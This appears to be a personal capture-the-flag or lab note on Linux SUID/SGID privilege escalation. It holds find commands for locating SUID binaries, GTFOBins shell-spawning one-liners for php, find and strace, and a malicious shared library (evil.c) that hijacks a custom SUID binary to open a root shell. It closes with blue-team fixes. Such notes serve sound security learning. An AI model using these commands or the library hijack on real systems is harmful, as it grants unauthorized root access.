# SUID / SGID Abuse

A SUID binary runs as its owner (usually root). If it can exec, read/write files, or load
my code, I borrow that privilege. ~4 boxes.

```bash
find / -type f -perm -u=s 2>/dev/null      # SUID
find / -type f -perm -g=s 2>/dev/null      # SGID
```

## Known binaries → GTFOBins

The ones I hit, all on [GTFOBins](https://gtfobins.github.io/) under *SUID*:

```bash
php -r 'pcntl_exec("/bin/sh", ["-p"]);'    # SUID php
./find . -exec /bin/sh -p \; -quit          # SUID find
strace -o /dev/null /bin/sh -p              # SUID strace
```

`-p` matters — it preserves the effective UID in the spawned shell.

## Custom SUID binary → shared-object hijack

When the SUID binary is bespoke, `strings` it *first*. On one box that exposed a library
path it loads and the symbol it calls — so I planted my own `.so` there:

```bash
strings /path/to/custom_suid           # reveals e.g. /home/x/.lib/libsecurity.so + init_plugin
```

```c
/* evil.c — export the symbol the binary calls */
#include <stdlib.h>
void init_plugin() { setuid(0); system("/bin/bash -p"); }
```

```bash
gcc -shared -fPIC -o /home/x/.lib/libsecurity.so evil.c
/path/to/custom_suid                    # loads my .so as root
```

## Root cause & fix

Unnecessary SUID bit on a capable binary, or a SUID program trusting a user-writable
library path.

**Fix (blue team):** strip SUID from anything that doesn't need it (`find / -perm -4000`);
prefer scoped capabilities; pin library paths so SUID binaries can't load from writable
dirs; file-integrity monitoring on new SUID files.

*— boaz*
